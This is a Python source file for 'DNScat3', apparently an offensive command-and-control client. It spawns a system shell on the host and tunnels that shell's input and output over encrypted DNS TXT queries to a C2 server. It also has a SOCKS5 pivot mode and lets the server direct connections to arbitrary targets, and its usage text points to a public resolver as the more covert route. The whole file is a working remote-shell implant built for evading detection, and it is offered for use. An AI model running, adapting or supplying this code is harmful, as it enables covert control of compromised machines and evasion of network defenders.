#!/usr/bin/env python3
"""
DNScat3 client — async parallel DNS tunnel with shell and SOCKS5 modes.

Modes:
  shell  (default) — spawns /bin/sh (Linux/macOS) or cmd.exe (Windows), tunnels its PTY I/O
  socks            — exposes a local SOCKS5 port; each connection opens a DNS tunnel channel

Usage:
  python3 client.py --domain 1337.codes --dns <C2-IP>
  python3 client.py --domain 1337.codes --dns <C2-IP> --mode socks --socks-port 1080

Domain requirement: ≤ 10 characters (e.g. 1337.codes, t.nl, c2.io).

Speed design:
  AsyncDNSSocket  — single asyncio UDP socket; all concurrent queries multiplexed by DNS
                    message ID, resolved by asyncio Futures. Zero threads, zero blocking.
  Pump workers    — CONCURRENT (64) coroutines, each dequeues one send-item, fires a DNS
                    query, awaits the response Future, processes downstream data.
  Window manager  — single coroutine enforces WINDOW_SIZE (128) per channel; issues ACK-poll
                    queries when nothing is waiting to send.
  EDNS0           — advertised on every query; server responds with up to 3800 bytes TXT.
  Labels          — 4 upstream labels × 30 bytes = 104 bytes plaintext per query.
                    FQDN = 214 + len(domain) chars; domain ≤ 10 → 224 chars < 253.
  Compression     — zstd (when zstandard installed) or zlib before upstream encryption;
                    downstream always zlib (Go client compat);
                    maybe_decompress auto-detects frame type on receipt.
"""

import argparse
import asyncio
import logging
import os
import struct
import sys
import time
from dataclasses import dataclass, field
from typing import Optional

from cryptography.exceptions import InvalidTag
from dnslib import DNSRecord, QTYPE, EDNS0

import proto
import crypto as cry

log = logging.getLogger('dnscat3.client')

MAX_RETRIES = 5
POLL_FAST   = 0.01   # seconds — adaptive poll when data is flowing
POLL_IDLE   = 0.10   # seconds — back off when quiet
RETRY_AFTER = 2.0    # seconds before retransmitting an unacked chunk


# ── Window entry ──────────────────────────────────────────────────────────────

@dataclass
class _WinEntry:
    ptype:       int
    ciphertext: bytes
    timestamp:  float
    retries:    int = 0


@dataclass
class _SendItem:
    ptype:      int
    channel_id: int
    seq:        int
    ciphertext: bytes


# ── Per-channel state ─────────────────────────────────────────────────────────

class Channel:
    def __init__(self, channel_id: int):
        self.channel_id  = channel_id
        self.send_buf:   asyncio.Queue   = asyncio.Queue()
        self.recv_queue: asyncio.Queue   = asyncio.Queue()
        self.up_seq:     int             = 0
        self.up_window:  dict[int, _WinEntry] = {}
        self.open_ack:   Optional[asyncio.Future] = None
        self.closed:     bool            = False


# ── Async DNS socket ──────────────────────────────────────────────────────────

class AsyncDNSSocket(asyncio.DatagramProtocol):
    """
    Single UDP socket multiplexing all concurrent DNS queries by 16-bit message ID.
    Each query awaits its own asyncio Future; datagram_received resolves it.
    """

    def __init__(self):
        self._pending: dict[int, asyncio.Future] = {}
        self._transport: Optional[asyncio.DatagramTransport] = None
        self._loop: Optional[asyncio.AbstractEventLoop] = None

    def connection_made(self, transport):
        self._transport = transport
        self._loop      = asyncio.get_event_loop()

    def datagram_received(self, data: bytes, addr):
        try:
            resp = DNSRecord.parse(data)
            txid = resp.header.id
            fut  = self._pending.pop(txid, None)
            if fut and not fut.done():
                fut.set_result(resp)
        except Exception:
            pass

    def error_received(self, exc):
        log.debug(f"DNS socket error: {exc}")

    async def query(self, qname: str, timeout: float = 3.0) -> Optional[DNSRecord]:
        req = DNSRecord.question(qname, qtype='TXT')
        req.add_ar(EDNS0(udp_len=proto.EDNS0_UDP))
        txid = req.header.id
        fut  = self._loop.create_future()
        self._pending[txid] = fut
        self._transport.sendto(req.pack())
        try:
            return await asyncio.wait_for(asyncio.shield(fut), timeout)
        except (asyncio.TimeoutError, Exception):
            self._pending.pop(txid, None)
            return None


# ── Bandwidth stats ───────────────────────────────────────────────────────────

class _Stats:
    def __init__(self):
        self.bytes_up = 0
        self.bytes_dn = 0
        self._prev_up = 0
        self._prev_dn = 0
        self._ts      = time.monotonic()

    def snapshot(self) -> str:
        now    = time.monotonic()
        dt     = max(now - self._ts, 0.001)
        up_ps  = (self.bytes_up - self._prev_up) / dt
        dn_ps  = (self.bytes_dn - self._prev_dn) / dt
        self._prev_up = self.bytes_up
        self._prev_dn = self.bytes_dn
        self._ts      = now
        return (f"↑{up_ps / 1024:.1f} KB/s  ↓{dn_ps / 1024:.1f} KB/s  "
                f"total ↑{self.bytes_up // 1024}KB ↓{self.bytes_dn // 1024}KB")


# ── DNScat3 client ────────────────────────────────────────────────────────────

class DNScat3Client:
    def __init__(self, domain: str, dns_server: str, dns_port: int = 53,
                 concurrent: int = proto.CONCURRENT, window: int = proto.WINDOW_SIZE):
        self.domain     = domain.rstrip('.')
        self.dns_server = dns_server
        self.dns_port   = dns_port
        self.concurrent = concurrent
        self.window     = window

        self._sid          = os.urandom(4)
        self._priv, self._pub = cry.gen_keypair()
        self._crypto: Optional[cry.SessionCrypto] = None

        self._channels: dict[int, Channel] = {}
        self._next_ch   = 1   # channel 0 = shell; 1-N = SOCKS5

        # Session-level downstream ordering (single monotonic dn_seq across all channels)
        self._dn_next  = 0
        self._dn_buf:  dict[int, tuple[int, bytes]] = {}

        # Shared send queue: (channel_id, seq, ciphertext)
        self._send_q:  asyncio.Queue = asyncio.Queue(maxsize=window * 4)
        self._dns:     Optional[AsyncDNSSocket] = None
        self._running  = True
        self._stats    = _Stats()
        self._tasks:   list[asyncio.Task] = []

    # ── Public entry points ───────────────────────────────────────────────────

    async def run_shell(self):
        await self._start_dns()
        log.info("sending HELLO…")
        if not await self._handshake():
            log.error("handshake failed"); return
        log.info("session established — spawning shell")

        ch0 = Channel(0)
        self._channels[0] = ch0

        import pty, fcntl, termios
        master, slave = pty.openpty()
        try:
            attrs    = termios.tcgetattr(slave)
            attrs[3] &= ~(termios.ECHO | termios.ICANON)
            termios.tcsetattr(slave, termios.TCSANOW, attrs)
        except Exception:
            pass

        pid = os.fork()
        if pid == 0:
            os.setsid()
            try:
                fcntl.ioctl(slave, termios.TIOCSCTTY, 0)
            except Exception:
                pass
            os.dup2(slave, 0); os.dup2(slave, 1); os.dup2(slave, 2)
            os.close(master); os.close(slave)
            shell = 'cmd.exe' if sys.platform == 'win32' else '/bin/sh'
            os.execv(shell, [shell])
            sys.exit(1)
        os.close(slave)

        loop = asyncio.get_event_loop()
        loop.add_reader(master, self._on_pty_data, master, ch0)
        self._launch_workers()
        self._tasks.append(asyncio.ensure_future(self._pty_writer(master, ch0)))
        self._tasks.append(asyncio.ensure_future(self._stats_loop()))
        await self._run_until_done()
        loop.remove_reader(master)
        try:
            os.close(master)
        except Exception:
            pass
        os.waitpid(pid, 0)

    async def run_socks(self, socks_port: int = 1080):
        await self._start_dns()
        log.info("sending HELLO…")
        if not await self._handshake():
            log.error("handshake failed"); return
        log.info(f"session established — SOCKS5 on 127.0.0.1:{socks_port}")

        srv = await asyncio.start_server(self._handle_socks5, '127.0.0.1', socks_port)
        self._launch_workers()
        self._tasks.append(asyncio.ensure_future(self._stats_loop()))
        async with srv:
            await self._run_until_done()

    # ── Setup ─────────────────────────────────────────────────────────────────

    async def _start_dns(self):
        loop = asyncio.get_event_loop()
        sock = AsyncDNSSocket()
        transport, protocol = await loop.create_datagram_endpoint(
            lambda: sock,
            remote_addr=(self.dns_server, self.dns_port),
        )
        self._dns = protocol

    def _launch_workers(self):
        self._tasks.append(asyncio.ensure_future(self._window_manager()))
        self._tasks.append(asyncio.ensure_future(self._retransmit_sweep()))
        for _ in range(self.concurrent):
            self._tasks.append(asyncio.ensure_future(self._pump_worker()))

    async def _run_until_done(self):
        try:
            while self._running:
                await asyncio.sleep(0.5)
        except asyncio.CancelledError:
            pass
        finally:
            self._running = False
            for t in self._tasks:
                t.cancel()
            await asyncio.gather(*self._tasks, return_exceptions=True)

    # ── Handshake ─────────────────────────────────────────────────────────────

    async def _handshake(self) -> bool:
        labels = proto.encode_upstream(proto.T_HELLO, self._sid, 0, 0, self._pub)
        qname  = '.'.join(labels) + '.' + self.domain
        delay  = 0.5
        for attempt in range(MAX_RETRIES):
            resp = await self._dns.query(qname, timeout=5.0)
            if resp:
                server_pub = self._extract_typed(resp, proto.T_HELLOR)
                if server_pub and len(server_pub) >= 32:
                    key          = cry.derive_shared_key(self._priv, server_pub[:32])
                    self._crypto = cry.SessionCrypto(key)
                    return True
            log.warning(f"handshake attempt {attempt + 1}/{MAX_RETRIES} failed, retry in {delay:.1f}s")
            await asyncio.sleep(delay)
            delay = min(delay * 2, 8)
        return False

    # ── Window manager ────────────────────────────────────────────────────────

    async def _window_manager(self):
        """Slice channel send_buf into chunks, encrypt, push to shared send queue."""
        interval = POLL_FAST
        while self._running:
            sent = False
            for ch in list(self._channels.values()):
                if ch.closed:
                    continue
                while len(ch.up_window) < self.window and not ch.send_buf.empty():
                    data = ch.send_buf.get_nowait()
                    for i in range(0, len(data), proto.MAX_UP_PAYLOAD):
                        chunk = data[i:i + proto.MAX_UP_PAYLOAD]
                        ct    = self._crypto.encrypt(ch.up_seq, ch.channel_id,
                                                     proto.compress(chunk))
                        entry = _WinEntry(proto.T_DATA, ct, time.monotonic())
                        ch.up_window[ch.up_seq] = entry
                        try:
                            self._send_q.put_nowait(_SendItem(proto.T_DATA, ch.channel_id, ch.up_seq, ct))
                        except asyncio.QueueFull:
                            break
                        ch.up_seq = (ch.up_seq + 1) & 0xFFFF
                        sent = True

            if not sent:
                # Send ACK-poll to receive any buffered downstream data
                ack_raw = struct.pack('>H', self._dn_next)
                labels  = proto.encode_upstream(proto.T_ACK, self._sid, 0, 0, ack_raw)
                qname   = '.'.join(labels) + '.' + self.domain
                resp    = await self._dns.query(qname)
                if resp:
                    await self._handle_response(resp)
                interval = min(interval * 1.5, POLL_IDLE)
                await asyncio.sleep(interval)
            else:
                interval = POLL_FAST

    # ── Pump workers ──────────────────────────────────────────────────────────

    async def _pump_worker(self):
        """Dequeue one item, fire a DNS query, process the response. Repeat."""
        while self._running:
            try:
                item = await asyncio.wait_for(self._send_q.get(), timeout=0.5)
            except asyncio.TimeoutError:
                continue
            labels = proto.encode_upstream(item.ptype, self._sid, item.seq,
                                           item.channel_id, item.ciphertext)
            qname  = '.'.join(labels) + '.' + self.domain
            resp   = await self._dns.query(qname)
            if resp:
                ch = self._channels.get(item.channel_id)
                if ch:
                    ch.up_window.pop(item.seq, None)
                await self._handle_response(resp)

    # ── Retransmit ────────────────────────────────────────────────────────────

    async def _retransmit_sweep(self):
        while self._running:
            await asyncio.sleep(0.5)
            now = time.monotonic()
            for ch in list(self._channels.values()):
                for seq, entry in list(ch.up_window.items()):
                    if now - entry.timestamp > RETRY_AFTER:
                        if entry.retries >= MAX_RETRIES:
                            ch.up_window.pop(seq, None)
                            log.warning(f"ch={ch.channel_id} seq={seq}: dropped after {MAX_RETRIES} retries")
                        else:
                            entry.retries   += 1
                            entry.timestamp  = now
                            try:
                                self._send_q.put_nowait(_SendItem(entry.ptype, ch.channel_id,
                                                                  seq, entry.ciphertext))
                            except asyncio.QueueFull:
                                pass

    # ── Response handling ─────────────────────────────────────────────────────

    async def _handle_response(self, resp: DNSRecord):
        raw = self._extract_raw_txt(resp)
        if not raw:
            return
        try:
            ptype, sid, dn_seq, channel_id, payload = proto.decode_downstream(raw)
        except Exception:
            return
        if sid != self._sid:
            return

        if ptype == proto.T_HELLOR:
            return  # already handled in _handshake

        if ptype == proto.T_FIN:
            log.info("server sent FIN — closing")
            self._running = False
            return

        if ptype == proto.T_ACK:
            if len(payload) >= 2:
                self._slide_windows(struct.unpack('>H', payload[:2])[0])
            return

        if ptype == proto.T_OPEN_ACK:
            ch = self._channels.get(channel_id)
            if ch and ch.open_ack and not ch.open_ack.done():
                try:
                    plain = self._crypto.decrypt(dn_seq, channel_id, payload)
                    ch.open_ack.set_result(plain[0] if plain else 1)
                except InvalidTag:
                    ch.open_ack.set_result(1)
            self._advance_downstream(dn_seq)
            return

        if ptype == proto.T_OPEN:
            await self._handle_server_open(dn_seq, channel_id, payload)
            self._advance_downstream(dn_seq)
            return

        if ptype == proto.T_CLOSE:
            ch = self._channels.get(channel_id)
            if ch:
                ch.closed = True
            self._advance_downstream(dn_seq)
            return

        if ptype == proto.T_DATA:
            if not self._crypto or not payload:
                return
            try:
                plain = self._crypto.decrypt(dn_seq, channel_id, payload)
            except InvalidTag:
                log.debug(f"decrypt fail dn_seq={dn_seq} ch={channel_id}")
                return
            plain = proto.maybe_decompress(plain)
            self._stats.bytes_dn += len(plain)

            # Session-level in-order delivery
            self._dn_buf[dn_seq] = (channel_id, plain)
            while self._dn_next in self._dn_buf:
                self._deliver_next_downstream_data()

    def _slide_windows(self, acked_next: int):
        for ch in self._channels.values():
            stale = [s for s in ch.up_window
                     if (acked_next - s - 1) & 0xFFFF < self.window]
            for s in stale:
                ch.up_window.pop(s, None)

    def _advance_downstream(self, dn_seq: int):
        """Advance downstream ordering for encrypted control packets."""
        if dn_seq == self._dn_next:
            self._dn_next = (self._dn_next + 1) & 0xFFFF
            while self._dn_next in self._dn_buf:
                self._deliver_next_downstream_data()

    def _deliver_next_downstream_data(self):
        ch_id, data = self._dn_buf.pop(self._dn_next)
        self._dn_next = (self._dn_next + 1) & 0xFFFF
        ch = self._channels.get(ch_id)
        if ch and not ch.closed:
            ch.recv_queue.put_nowait(data)

    @staticmethod
    def _extract_raw_txt(resp: DNSRecord) -> Optional[bytes]:
        for rr in resp.rr:
            if rr.rtype == QTYPE.TXT:
                parts = rr.rdata.data if hasattr(rr.rdata, 'data') else [bytes(rr.rdata)]
                return proto.join_txt(parts)
        return None

    def _extract_typed(self, resp: DNSRecord, expected_ptype: int) -> Optional[bytes]:
        raw = self._extract_raw_txt(resp)
        if not raw:
            return None
        try:
            ptype, _, _, _, payload = proto.decode_downstream(raw)
            return payload if ptype == expected_ptype else None
        except Exception:
            return None

    # ── PTY integration ───────────────────────────────────────────────────────

    def _on_pty_data(self, master_fd: int, ch: Channel):
        """Called by event loop when shell produces output."""
        try:
            data = os.read(master_fd, proto.MAX_UP_PAYLOAD * 8)
            if data:
                self._stats.bytes_up += len(data)
                ch.send_buf.put_nowait(data)
        except OSError:
            self._running = False

    async def _pty_writer(self, master_fd: int, ch: Channel):
        """Write downstream data to shell stdin."""
        while self._running and not ch.closed:
            try:
                data = await asyncio.wait_for(ch.recv_queue.get(), timeout=1.0)
                os.write(master_fd, data)
            except asyncio.TimeoutError:
                continue
            except OSError:
                break

    # ── SOCKS5 (client-side proxy mode) ───────────────────────────────────────

    async def _handle_socks5(self, reader: asyncio.StreamReader,
                             writer: asyncio.StreamWriter):
        """
        Local SOCKS5 listener on the target. Each connection sends T_OPEN upstream,
        the server makes the TCP connection to the destination, and traffic is bridged.
        """
        try:
            hdr = await asyncio.wait_for(reader.read(2), timeout=5)
            if len(hdr) < 2 or hdr[0] != 0x05:
                writer.close(); return
            await reader.read(hdr[1])
            writer.write(b'\x05\x00'); await writer.drain()

            req = await asyncio.wait_for(reader.read(4), timeout=5)
            if len(req) < 4 or req[1] != 0x01:
                writer.write(b'\x05\x07\x00\x01' + b'\x00' * 6)
                await writer.drain(); writer.close(); return

            atyp = req[3]
            if atyp == proto.ATYP_IPV4:
                addr_bytes = await reader.read(4)
            elif atyp == proto.ATYP_DOMAIN:
                n          = (await reader.read(1))[0]
                raw_domain = await reader.read(n)
                addr_bytes = bytes([n]) + raw_domain
            elif atyp == proto.ATYP_IPV6:
                addr_bytes = await reader.read(16)
            else:
                writer.write(b'\x05\x08\x00\x01' + b'\x00' * 6)
                await writer.drain(); writer.close(); return

            port_bytes = await reader.read(2)

            ch_id = self._next_ch
            self._next_ch += 1
            ch    = Channel(ch_id)
            ch.open_ack = asyncio.get_event_loop().create_future()
            self._channels[ch_id] = ch

            # Encrypt and enqueue T_OPEN upstream
            open_pl = bytes([atyp]) + addr_bytes + port_bytes
            ct      = self._crypto.encrypt(ch.up_seq, ch_id, open_pl)
            ch.up_window[ch.up_seq] = _WinEntry(proto.T_OPEN, ct, time.monotonic())
            try:
                self._send_q.put_nowait(_SendItem(proto.T_OPEN, ch_id, ch.up_seq, ct))
            except asyncio.QueueFull:
                pass
            ch.up_seq = (ch.up_seq + 1) & 0xFFFF

            try:
                status = await asyncio.wait_for(ch.open_ack, timeout=15)
            except asyncio.TimeoutError:
                status = 2

            if status != 0:
                writer.write(b'\x05\x05\x00\x01' + b'\x00' * 6)
                await writer.drain(); writer.close()
                ch.closed = True; return

            writer.write(b'\x05\x00\x00\x01' + b'\x00' * 6)
            await writer.drain()

            async def _local_to_tunnel():
                while not ch.closed and self._running:
                    try:
                        data = await asyncio.wait_for(reader.read(proto.MAX_UP_PAYLOAD), 30)
                        if not data:
                            break
                        self._stats.bytes_up += len(data)
                        await ch.send_buf.put(data)
                    except (asyncio.TimeoutError, ConnectionResetError):
                        break
                ch.closed = True

            async def _tunnel_to_local():
                while not ch.closed and self._running:
                    try:
                        data = await asyncio.wait_for(ch.recv_queue.get(), 30)
                        writer.write(data)
                        await writer.drain()
                    except (asyncio.TimeoutError, ConnectionResetError):
                        break
                try:
                    writer.close()
                except Exception:
                    pass

            await asyncio.gather(_local_to_tunnel(), _tunnel_to_local(),
                                 return_exceptions=True)
        except Exception as e:
            log.debug(f"socks5 handler: {e}")
            try:
                writer.close()
            except Exception:
                pass

    async def _handle_server_open(self, dn_seq: int, channel_id: int, payload: bytes):
        """Handle server-side SOCKS: server asks this client to connect to a target."""
        if not self._crypto or not payload:
            return
        try:
            plain = self._crypto.decrypt(dn_seq, channel_id, payload)
        except InvalidTag:
            log.debug(f"T_OPEN decrypt fail dn_seq={dn_seq} ch={channel_id}")
            return

        ch = self._channels.get(channel_id)
        if not ch:
            ch = Channel(channel_id)
            self._channels[channel_id] = ch

        status = 0
        reader = writer = None
        try:
            addr, port = self._parse_open_target(plain)
            reader, writer = await asyncio.wait_for(asyncio.open_connection(addr, port), timeout=10)
            log.info(f"server-open ch={channel_id} connected {addr}:{port}")
        except Exception as e:
            log.debug(f"server-open ch={channel_id} failed: {e}")
            status = 2

        await self._send_control(proto.T_OPEN_ACK, ch, bytes([status]))
        if status != 0 or not reader or not writer:
            ch.closed = True
            return

        async def _remote_to_tunnel():
            while self._running and not ch.closed:
                try:
                    data = await asyncio.wait_for(reader.read(proto.MAX_UP_PAYLOAD), timeout=30)
                except asyncio.TimeoutError:
                    continue
                except (ConnectionResetError, asyncio.IncompleteReadError):
                    break
                if not data:
                    break
                self._stats.bytes_up += len(data)
                await ch.send_buf.put(data)

        async def _tunnel_to_remote():
            while self._running and not ch.closed:
                try:
                    data = await asyncio.wait_for(ch.recv_queue.get(), timeout=30)
                    writer.write(data)
                    await writer.drain()
                except asyncio.TimeoutError:
                    continue
                except (ConnectionResetError, OSError):
                    break
            ch.closed = True
            try:
                writer.close()
                await writer.wait_closed()
            except Exception:
                pass

        self._tasks.append(asyncio.ensure_future(_remote_to_tunnel()))
        self._tasks.append(asyncio.ensure_future(_tunnel_to_remote()))

    async def _send_control(self, ptype: int, ch: Channel, plaintext: bytes):
        ct = self._crypto.encrypt(ch.up_seq, ch.channel_id, plaintext)
        ch.up_window[ch.up_seq] = _WinEntry(ptype, ct, time.monotonic())
        try:
            self._send_q.put_nowait(_SendItem(ptype, ch.channel_id, ch.up_seq, ct))
        except asyncio.QueueFull:
            pass
        ch.up_seq = (ch.up_seq + 1) & 0xFFFF

    @staticmethod
    def _parse_open_target(open_payload: bytes) -> tuple[str, int]:
        import socket as _sock
        if not open_payload:
            raise ValueError('empty open payload')
        atyp = open_payload[0]
        if atyp == proto.ATYP_IPV4:
            if len(open_payload) < 7:
                raise ValueError('short IPv4 open payload')
            return _sock.inet_ntoa(open_payload[1:5]), struct.unpack('>H', open_payload[5:7])[0]
        if atyp == proto.ATYP_DOMAIN:
            if len(open_payload) < 2:
                raise ValueError('short domain open payload')
            n = open_payload[1]
            if len(open_payload) < 4 + n:
                raise ValueError('truncated domain open payload')
            return open_payload[2:2 + n].decode(), struct.unpack('>H', open_payload[2 + n:4 + n])[0]
        if atyp == proto.ATYP_IPV6:
            if len(open_payload) < 19:
                raise ValueError('short IPv6 open payload')
            return _sock.inet_ntop(_sock.AF_INET6, open_payload[1:17]), struct.unpack('>H', open_payload[17:19])[0]
        raise ValueError(f'unknown ATYP {atyp:#x}')

    # ── Stats loop ────────────────────────────────────────────────────────────

    async def _stats_loop(self):
        while self._running:
            await asyncio.sleep(5)
            active  = sum(1 for c in self._channels.values() if not c.closed)
            in_fly  = sum(len(c.up_window) for c in self._channels.values())
            cap     = self.window * max(len(self._channels), 1)
            print(f"[stats] {self._stats.snapshot()}  "
                  f"window={in_fly}/{cap}  channels={active}",
                  file=sys.stderr, flush=True)


# ── Entry point ───────────────────────────────────────────────────────────────

def main():
    ap = argparse.ArgumentParser(
        description='DNScat3 — fast encrypted DNS C2 client',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Domain must be ≤ 10 characters (e.g. 1337.codes, t.nl, c2.io).

Examples:
  # Shell via C2 IP directly (fastest — full EDNS0 3800B/response):
  python3 client.py --domain 1337.codes --dns 10.10.14.1

  # Shell via recursive resolver (slower but more covert):
  python3 client.py --domain 1337.codes --dns 8.8.8.8

  # SOCKS5 proxy mode:
  python3 client.py --domain 1337.codes --dns 10.10.14.1 --mode socks
        """,
    )
    ap.add_argument('--domain',     required=True,
                    help='DNS tunnel domain ≤ 10 chars')
    ap.add_argument('--dns',        default='8.8.8.8',
                    help='DNS server IP  (use C2 IP for full speed)')
    ap.add_argument('--port',       type=int, default=53,
                    help='DNS port  (default 53)')
    ap.add_argument('--mode',       choices=['shell', 'socks'], default='shell',
                    help='Tunnel mode (default: shell)')
    ap.add_argument('--socks-port', type=int, default=1080,
                    help='Local SOCKS5 port in socks mode  (default 1080)')
    ap.add_argument('--concurrent', type=int, default=proto.CONCURRENT,
                    help=f'Parallel DNS queries  (default {proto.CONCURRENT})')
    ap.add_argument('--window',     type=int, default=proto.WINDOW_SIZE,
                    help=f'Sliding window size  (default {proto.WINDOW_SIZE})')
    ap.add_argument('--debug',      action='store_true')
    args = ap.parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.debug else logging.INFO,
        format='[%(asctime)s] %(levelname)s  %(message)s',
        datefmt='%H:%M:%S',
    )

    try:
        proto.validate_domain(args.domain)
    except ValueError as e:
        print(f"error: {e}", file=sys.stderr)
        sys.exit(1)

    client = DNScat3Client(
        args.domain, args.dns, args.port,
        args.concurrent, args.window,
    )
    try:
        if args.mode == 'shell':
            asyncio.run(client.run_shell())
        else:
            asyncio.run(client.run_socks(args.socks_port))
    except KeyboardInterrupt:
        pass


if __name__ == '__main__':
    main()
